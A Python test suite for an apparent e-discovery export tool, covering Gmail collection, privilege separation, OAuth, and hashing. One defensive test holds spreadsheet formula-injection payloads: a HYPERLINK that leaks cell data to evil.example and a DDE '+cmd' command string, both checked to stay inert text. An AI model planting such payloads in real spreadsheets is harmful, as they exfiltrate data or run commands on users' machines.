import datetime
import hashlib
import io
import pathlib
import zipfile
from urllib import parse

import httpx
import openpyxl
import pytest
from fastapi import testclient

from exhibit_dock.backend import api
from exhibit_dock.backend import config
from exhibit_dock.backend import demo_mailbox
from exhibit_dock.backend import export
from exhibit_dock.backend import gmail_client
from exhibit_dock.backend import main
from exhibit_dock.backend import mime_parse
from exhibit_dock.backend import sealing
from exhibit_dock.backend import store
from exhibit_dock.tests.backend import conftest

WRITE = conftest.WRITE


def _decide_all(client, matter_id: str) -> list[dict]:
    docs = client.get(f"/api/matters/{matter_id}/documents").json()
    for doc in docs:
        if "privileged" in doc["hint_kinds"]:
            decision = "privileged"
        elif "sensitive" in doc["hint_kinds"]:
            decision = "redact"
        else:
            decision = "produce"
        response = client.put(
            f"/api/matters/{matter_id}/documents/{doc['id']}/decision",
            json={"decision": decision},
            headers=WRITE,
        )
        assert response.status_code == 200
    return docs


def test_collection_dedupes_and_threads(client) -> None:
    matter_id = conftest.collected_matter(client)
    docs = client.get(f"/api/matters/{matter_id}/documents").json()
    names = [d["file_name"] for d in docs]
    assert names == [
        "2025-03-04_0912_FounderA_Vesting_Schedule_One_Year_Cliff.pdf",
        "2025-04-10_1430_Investor_Mutual_NDA_Pilot.pdf",
        "2025-05-12_1605_to_13_Investor_Important_Next_Steps_Thread.pdf",
        "2025-05-14_1100_BlakeRivera_Question_Term_Sheet.pdf",
        "2025-06-02_1020_JordanEllis_Pilot_Results_Pricing.pdf",
    ]
    assert docs[0]["custodians"] == ["Avery", "Blake"]
    runs = client.get(f"/api/matters/{matter_id}/runs").json()
    assert len(runs) == 4 and all(r["finished_ms"] for r in runs)


def test_collecting_again_adds_nothing_new(client) -> None:
    matter_id = conftest.collected_matter(client)
    account = client.get(f"/api/matters/{matter_id}/accounts").json()[0]
    again = client.post(
        f"/api/matters/{matter_id}/accounts/{account['id']}/collect", headers=WRITE
    ).json()
    assert again["added"] == 0


def test_export_layout_index_and_natives(client, tmp_path) -> None:
    matter_id = conftest.collected_matter(client)
    _decide_all(client, matter_id)
    built = client.post(f"/api/matters/{matter_id}/exports", headers=WRITE)
    assert built.status_code == 200, built.text
    summary = built.json()["summary"]

    # Only the sealed archives (the handoff and the privileged set) stay on disk.
    stored = config.packets_dir() / matter_id
    assert sorted(p.name for p in stored.iterdir()) == [
        f"{summary['folder']}.zip.sealed",
        f"{summary['privileged_folder']}.zip.sealed",
    ]

    archive = client.get(
        f"/api/matters/{matter_id}/exports/{built.json()['id']}/download"
    )
    assert archive.status_code == 200
    with zipfile.ZipFile(io.BytesIO(archive.content)) as zipped:
        zipped.extractall(tmp_path / "out")
    folder = tmp_path / "out" / summary["folder"]

    ready = sorted(p.name for p in (folder / export.READY).iterdir())
    assert (
        ready[2]
        == "2025-04-10_1430_Investor_Mutual_NDA_Pilot_att01_Mutual_NDA_signed.pdf"
    )
    assert ready[1] == "2025-04-10_1430_Investor_Mutual_NDA_Pilot.pdf"
    assert not any("Term_Sheet" in name for name in ready)
    assert not (folder / export.PRIVILEGED).exists()

    natives = {p.name: p for p in (folder / export.NATIVES).iterdir()}
    assert (
        "2025-05-12_1605_to_13_Investor_Important_Next_Steps_Thread_msg2.eml" in natives
    )
    assert (
        natives["2025-05-12_1605_to_13_Investor_Important_Next_Steps_Thread_msg2.eml"]
        .read_bytes()
        .startswith(b"Message-ID")
    )
    nda = natives[
        "2025-04-10_1430_Investor_Mutual_NDA_Pilot_att01_Mutual_NDA_signed.pdf"
    ]
    assert nda.read_bytes().startswith(b"%PDF")

    book = openpyxl.load_workbook(folder / export.INDEX)
    header = next(book["Index"].iter_rows(values_only=True))
    assert header == ("Filename", "Date", "Document Type", "Relevance / Privilege Flag")
    rows = list(book["Index"].iter_rows(min_row=2, values_only=True))
    assert all(not row[0].startswith(export.PRIVILEGED) for row in rows)
    assert any("needs redaction" in row[3] for row in rows)

    for line in (folder / "HASHES.sha256").read_text().splitlines():
        digest, relative = line.split("  ", 1)
        assert hashlib.sha256((folder / relative).read_bytes()).hexdigest() == digest

    checks = {c["name"]: c["passed"] for c in summary["checks"]}
    assert (
        checks["Timestamps visible"]
        and checks["No duplicate threads"]
        and checks["Everything reviewed"]
    )
    assert checks["Text-searchable"] is False  # the demo's PNG attachment needs OCR


def _workbook_text(book: openpyxl.Workbook) -> str:
    return "\n".join(
        str(value)
        for ws in book.worksheets
        for row in ws.iter_rows(values_only=True)
        for value in row
        if value is not None
    )


def test_privileged_documents_stay_out_of_the_handoff(client, tmp_path) -> None:
    matter_id = conftest.collected_matter(client)
    docs = _decide_all(client, matter_id)
    held = next(d for d in docs if "privileged" in d["hint_kinds"])
    client.put(
        f"/api/matters/{matter_id}/documents/{held['id']}/decision",
        json={"decision": "privileged", "note": "advice on the term sheet"},
        headers=WRITE,
    )
    built = client.post(f"/api/matters/{matter_id}/exports", headers=WRITE).json()
    summary = built["summary"]
    stem = held["file_name"].removesuffix(".pdf")
    url = f"/api/matters/{matter_id}/exports/{built['id']}/download"

    # The handoff zip: not a file, a row, a quote or a note of the privileged one.
    with zipfile.ZipFile(io.BytesIO(client.get(url).content)) as zipped:
        assert not any(stem in n or export.PRIVILEGED in n for n in zipped.namelist())
        zipped.extractall(tmp_path / "handoff")
    handoff = tmp_path / "handoff" / summary["folder"]
    text = _workbook_text(openpyxl.load_workbook(handoff / export.INDEX))
    assert stem not in text and "advice on the term sheet" not in text
    assert "Question on the term sheet" not in text
    assert "1 privileged documents are not in this folder" in text
    assert stem not in (handoff / "HASHES.sha256").read_text()

    # The privileged set: its own zip, asked for by name, with its own log and hashes.
    with zipfile.ZipFile(
        io.BytesIO(client.get(url, params={"part": "privileged"}).content)
    ) as zipped:
        zipped.extractall(tmp_path / "held")
    held_folder = tmp_path / "held" / summary["privileged_folder"]
    assert (held_folder / export.PRIVILEGED / held["file_name"]).exists()
    assert any((held_folder / export.PRIVILEGED / "natives").iterdir())
    log = _workbook_text(openpyxl.load_workbook(held_folder / export.PRIVILEGE_LOG))
    assert stem in log and "advice on the term sheet" in log
    assert not (held_folder / export.READY).exists()
    for line in (held_folder / "HASHES.sha256").read_text().splitlines():
        digest, relative = line.split("  ", 1)
        assert (
            hashlib.sha256((held_folder / relative).read_bytes()).hexdigest() == digest
        )

    assert client.get(url, params={"part": "other"}).status_code == 404
    events = [
        a["action"] for a in client.get(f"/api/matters/{matter_id}/activity").json()
    ]
    assert "privileged_downloaded" in events
    stored = sorted(p.name for p in (config.packets_dir() / matter_id).iterdir())
    assert stored == sorted(
        f"{n}.zip.sealed" for n in (summary["folder"], summary["privileged_folder"])
    )


def test_an_export_with_nothing_privileged_has_no_privileged_part(client) -> None:
    matter_id = conftest.collected_matter(client)
    doc = client.get(f"/api/matters/{matter_id}/documents").json()[0]
    client.put(
        f"/api/matters/{matter_id}/documents/{doc['id']}/decision",
        json={"decision": "produce"},
        headers=WRITE,
    )
    built = client.post(f"/api/matters/{matter_id}/exports", headers=WRITE).json()
    assert built["summary"]["privileged_folder"] == ""
    url = f"/api/matters/{matter_id}/exports/{built['id']}/download"
    assert client.get(url, params={"part": "privileged"}).status_code == 404


def test_unreviewed_documents_are_left_out_and_reported(client) -> None:
    matter_id = conftest.collected_matter(client)
    doc = client.get(f"/api/matters/{matter_id}/documents").json()[0]
    client.put(
        f"/api/matters/{matter_id}/documents/{doc['id']}/decision",
        json={"decision": "produce"},
        headers=WRITE,
    )
    summary = client.post(f"/api/matters/{matter_id}/exports", headers=WRITE).json()[
        "summary"
    ]
    assert [f["name"] for f in summary["files"]] == [doc["file_name"]]
    reviewed = next(c for c in summary["checks"] if c["name"] == "Everything reviewed")
    assert not reviewed["passed"] and reviewed["detail"].startswith("4 documents")


def test_export_needs_a_decision_first(client) -> None:
    matter_id = conftest.collected_matter(client)
    assert (
        client.post(f"/api/matters/{matter_id}/exports", headers=WRITE).status_code
        == 409
    )


def test_bad_decision_and_unknown_ids(client) -> None:
    matter_id = conftest.collected_matter(client)
    doc = client.get(f"/api/matters/{matter_id}/documents").json()[0]
    assert (
        client.put(
            f"/api/matters/{matter_id}/documents/{doc['id']}/decision",
            json={"decision": "x"},
            headers=WRITE,
        ).status_code
        == 400
    )
    assert client.get(f"/api/matters/{matter_id}/documents/nope").status_code == 404
    assert client.get("/api/matters/nope").status_code == 404


def test_preview_is_a_pdf(client) -> None:
    matter_id = conftest.collected_matter(client)
    doc = client.get(f"/api/matters/{matter_id}/documents").json()[0]
    preview = client.get(f"/api/matters/{matter_id}/documents/{doc['id']}/preview.pdf")
    assert preview.headers[
        "content-type"
    ] == "application/pdf" and preview.content.startswith(b"%PDF")


def test_writes_need_the_tool_header_and_a_local_origin(client) -> None:
    assert client.post("/api/matters", json={"name": "x"}).status_code == 403
    cross = client.post(
        "/api/matters",
        json={"name": "x"},
        headers={**WRITE, "Origin": "https://evil.example"},
    )
    assert cross.status_code == 403
    assert (
        client.post(
            "/api/matters",
            json={"name": "x"},
            headers={**WRITE, "Origin": "http://127.0.0.1:5193"},
        ).status_code
        == 200
    )


def test_a_foreign_host_is_refused(client) -> None:
    assert (
        client.get("/api/matters", headers={"Host": "evil.example"}).status_code == 421
    )
    assert (
        client.get("/api/matters", headers={"Host": "127.0.0.1:8070"}).status_code
        == 200
    )


def test_activity_records_each_step(client) -> None:
    matter_id = conftest.collected_matter(client)
    actions = [
        row["action"] for row in client.get(f"/api/matters/{matter_id}/activity").json()
    ]
    assert actions.count("collected") == 2 and actions[-1] == "matter_created"


def test_data_folders_are_private_to_this_user(client) -> None:
    conftest.collected_matter(client)
    for folder in (config.data_dir(), config.natives_dir(), config.packets_dir()):
        assert folder.stat().st_mode & 0o077 == 0, folder
    for folder in config.natives_dir().rglob("*"):
        if folder.is_dir():
            assert folder.stat().st_mode & 0o077 == 0, folder


class _HostileMailbox:
    """The demo mailbox plus one message whose Date overflows and one Gmail lost."""

    def __init__(self) -> None:
        self._inner = demo_mailbox.DemoMailbox("avery")

    def address(self) -> str:
        return self._inner.address()

    def search(self, query: str, limit: int) -> gmail_client.ListResult:
        listed = self._inner.search(query, limit)
        return gmail_client.ListResult(
            ids=["bad-date", "gone", *listed.ids], history_id=listed.history_id
        )

    def fetch(self, gmail_id: str) -> gmail_client.RawMessage:
        if gmail_id == "gone":
            raise gmail_client.MessageUnavailable("Gmail no longer has this message.")
        if gmail_id == "bad-date":
            raw = (
                b"From: x@mail.example\r\nMessage-ID: <bad@mail.example>\r\n"
                b"Date: Mon, 1 Jan 2025 99999999999:00:00 +0000\r\n\r\nbody\r\n"
            )
            return gmail_client.RawMessage(gmail_id, "", 1, [], raw)
        return self._inner.fetch(gmail_id)


def test_one_hostile_message_does_not_stop_collection(monkeypatch) -> None:
    exploding = mime_parse.parse

    def parse(raw: bytes) -> mime_parse.ParsedMessage:
        if b"<bad@mail.example>" in raw:
            raise OverflowError("signed integer is greater than maximum")
        return exploding(raw)

    monkeypatch.setattr(mime_parse, "parse", parse)
    client = testclient.TestClient(
        main.build_app(api.Deps(mailbox_factory=lambda _a: _HostileMailbox())),
        base_url=conftest.LOCAL,
    )
    matter = client.post(
        "/api/matters", json={"name": "m", "brief": conftest.BRIEF}, headers=WRITE
    ).json()
    account = client.post(
        f"/api/matters/{matter['id']}/accounts/demo",
        json={"mailbox": "avery"},
        headers=WRITE,
    ).json()
    url = f"/api/matters/{matter['id']}/accounts/{account['id']}/collect"
    first = client.post(url, headers=WRITE)
    assert first.status_code == 200, first.text
    assert first.json()["added"] > 0 and first.json()["failed"] > 0
    runs = client.get(f"/api/matters/{matter['id']}/runs").json()
    reasons = {f["gmail_id"]: f["error"] for r in runs for f in r["failures"]}
    assert set(reasons) == {"bad-date", "gone"}
    assert "OverflowError" in reasons["bad-date"]
    # Nothing of the unreadable message was kept, and the next run tries it again
    # without wedging: the readable messages are not fetched twice.
    assert not list(config.natives_dir().rglob("bad-date.eml"))
    again = client.post(url, headers=WRITE).json()
    assert again["added"] == 0 and again["failed"] == first.json()["failed"]
    assert client.get(f"/api/matters/{matter['id']}/documents").status_code == 200


def test_disconnect_revokes_the_grant_at_google(google_client) -> None:
    REVOKED.clear()
    matter = google_client.post(
        "/api/matters", json={"name": "m"}, headers=WRITE
    ).json()
    start = google_client.post(
        f"/api/matters/{matter['id']}/accounts/google",
        json={"custodian": "Avery"},
        headers=WRITE,
    ).json()
    state = parse.parse_qs(parse.urlparse(start["url"]).query)["state"][0]
    google_client.get(
        "/api/oauth/callback",
        params={"state": state, "code": "c"},
        follow_redirects=False,
    )
    account = google_client.get(f"/api/matters/{matter['id']}/accounts").json()[0]
    gone = google_client.delete(
        f"/api/matters/{matter['id']}/accounts/{account['id']}", headers=WRITE
    ).json()
    assert gone == {"ok": True, "revoked": True} and REVOKED == [REFRESH]
    assert store.get_account(matter["id"], account["id"])["sealed_secret"] == ""


def test_a_new_message_in_a_decided_thread_needs_review_again(client) -> None:
    matter_id = conftest.collected_matter(client)
    thread = next(
        d
        for d in client.get(f"/api/matters/{matter_id}/documents").json()
        if d["messages"] > 1
    )
    client.put(
        f"/api/matters/{matter_id}/documents/{thread['id']}/decision",
        json={"decision": "produce"},
        headers=WRITE,
    )
    # Drop the decision on one message, as if it arrived after the review.
    with store._conn() as conn:
        conn.execute(
            "DELETE FROM decision WHERE doc_key = (SELECT MAX(doc_key) FROM decision)"
        )
    reopened = client.get(f"/api/matters/{matter_id}/documents/{thread['id']}").json()
    assert reopened["decision"] == "unreviewed"
    assert reopened["new_since_decision"] == 1
    built = client.post(f"/api/matters/{matter_id}/exports", headers=WRITE)
    assert built.status_code == 409  # nothing decided is left to ship


def test_a_native_that_changed_since_capture_stops_the_export(client) -> None:
    matter_id = conftest.collected_matter(client)
    _decide_all(client, matter_id)
    with store._conn() as conn:
        conn.execute(
            "UPDATE message SET sha256 = ? WHERE matter_id = ?", ("0" * 64, matter_id)
        )
    refused = client.post(f"/api/matters/{matter_id}/exports", headers=WRITE)
    assert refused.status_code == 409
    assert "hash recorded when it was collected" in refused.json()["detail"]
    # Nothing was left behind in the clear, and no export was recorded.
    assert list((config.packets_dir() / matter_id).iterdir()) == []
    assert client.get(f"/api/matters/{matter_id}/exports").json() == []


def test_two_exports_in_the_same_second_get_different_folders(client) -> None:
    matter_id = conftest.collected_matter(client)
    _decide_all(client, matter_id)
    first = client.post(f"/api/matters/{matter_id}/exports", headers=WRITE).json()
    second = client.post(f"/api/matters/{matter_id}/exports", headers=WRITE).json()
    assert first["folder"] != second["folder"]
    assert (
        first["summary"]["privileged_folder"] != second["summary"]["privileged_folder"]
    )


def test_folder_names_take_a_suffix_when_the_second_is_taken(
    tmp_path, monkeypatch
) -> None:
    class Frozen(datetime.datetime):
        @classmethod
        def now(cls, tz=None):  # noqa: ANN001, ANN206
            return datetime.datetime(2026, 1, 2, 3, 4, 5, tzinfo=tz)

    monkeypatch.setattr(export.datetime, "datetime", Frozen)
    (tmp_path / "handoff_20260102-030405.zip.sealed").write_bytes(b"x")
    assert export._claim_folder(tmp_path).name == "handoff_20260102-030405_2"
    assert export._claim_folder(tmp_path).name == "handoff_20260102-030405_3"


REFRESH = "refresh-token-for-the-sealing-test"
REVOKED: list[str] = []


def _google_transport(
    scope: str = "https://www.googleapis.com/auth/gmail.readonly",
) -> httpx.MockTransport:
    def handler(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/revoke":
            REVOKED.append(parse.parse_qs(request.content.decode())["token"][0])
            return httpx.Response(200)
        if request.url.path == "/token":
            form = parse.parse_qs(request.content.decode())
            if form["grant_type"] == ["authorization_code"]:
                assert form["code_verifier"][0]
                return httpx.Response(
                    200,
                    json={
                        "refresh_token": REFRESH,
                        "access_token": "a",
                        "scope": scope,
                    },
                )
            return httpx.Response(200, json={"access_token": "a-2", "expires_in": 3600})
        if request.url.path.endswith("/profile"):
            return httpx.Response(
                200, json={"emailAddress": "person@mail.example", "historyId": "9"}
            )
        return httpx.Response(404)

    return httpx.MockTransport(handler)


@pytest.fixture
def google_client(monkeypatch):
    monkeypatch.setenv("EXHIBIT_DOCK_GOOGLE_CLIENT_ID", "cid")
    monkeypatch.setenv("EXHIBIT_DOCK_GOOGLE_CLIENT_SECRET", "csecret")
    return testclient.TestClient(
        main.build_app(api.Deps(http=httpx.Client(transport=_google_transport()))),
        base_url=conftest.LOCAL,
    )


def test_google_connect_round_trip(google_client) -> None:
    matter = google_client.post(
        "/api/matters", json={"name": "m"}, headers=WRITE
    ).json()
    start = google_client.post(
        f"/api/matters/{matter['id']}/accounts/google",
        json={"custodian": "Avery"},
        headers=WRITE,
    ).json()
    query = parse.parse_qs(parse.urlparse(start["url"]).query)
    assert query["scope"] == ["https://www.googleapis.com/auth/gmail.readonly"]
    assert query["code_challenge_method"] == ["S256"]
    back = google_client.get(
        "/api/oauth/callback",
        params={"state": query["state"][0], "code": "c"},
        follow_redirects=False,
    )
    assert back.status_code == 303 and back.headers["location"].endswith("connect=ok")
    accounts = google_client.get(f"/api/matters/{matter['id']}/accounts").json()
    assert [(a["address"], a["kind"]) for a in accounts] == [
        ("person@mail.example", "gmail")
    ]
    stored = store.get_account(matter["id"], accounts[0]["id"])
    assert sealing.open_sealed(stored["id"], stored["sealed_secret"]) == REFRESH
    replay = google_client.get(
        "/api/oauth/callback",
        params={"state": query["state"][0], "code": "c"},
        follow_redirects=False,
    )
    assert replay.headers["location"].endswith("connect=expired")


def test_google_connect_needs_setup(client) -> None:
    matter = client.post("/api/matters", json={"name": "m"}, headers=WRITE).json()
    assert (
        client.post(
            f"/api/matters/{matter['id']}/accounts/google",
            json={"custodian": "A"},
            headers=WRITE,
        ).status_code
        == 409
    )
    assert client.get("/api/config").json()["google_ready"] is False


def test_index_cells_that_look_like_formulas_stay_text() -> None:
    hostile = '=HYPERLINK("http://evil.example/?"&A2,"x")'
    entry = export.Entry(
        filename="2025-01-02_Someone_Hello.pdf",
        folder=export.READY,
        date="2025-01-02 09:00 PST",
        doc_type="Email",
        flag="Relevant",
        detail={"from": "+cmd|' /C calc'!A0", "subject": hostile, "custodians": "@SUM(1+1)",
                "received": "-2+3", "message_ids": "<a@b>", "native_sha256": "0", "messages": 1},
    )  # fmt: skip
    check = export.Check("Note", False, "=1+1")
    book = openpyxl.load_workbook(
        io.BytesIO(export._index_workbook([entry], [], [check]))
    )
    seen = {}
    for ws in book.worksheets:
        for row in ws.iter_rows():
            for cell in row:
                if isinstance(cell.value, str) and cell.value[:1] in "=+-@":
                    assert cell.data_type == "s" and cell.quotePrefix, cell.coordinate
                    seen[cell.value] = ws.title
    # The evidence text itself is kept verbatim.
    assert seen[hostile] == "Detail" and seen["=1+1"] == "Checks"
    assert {"+cmd|' /C calc'!A0", "@SUM(1+1)", "-2+3"} <= set(seen)
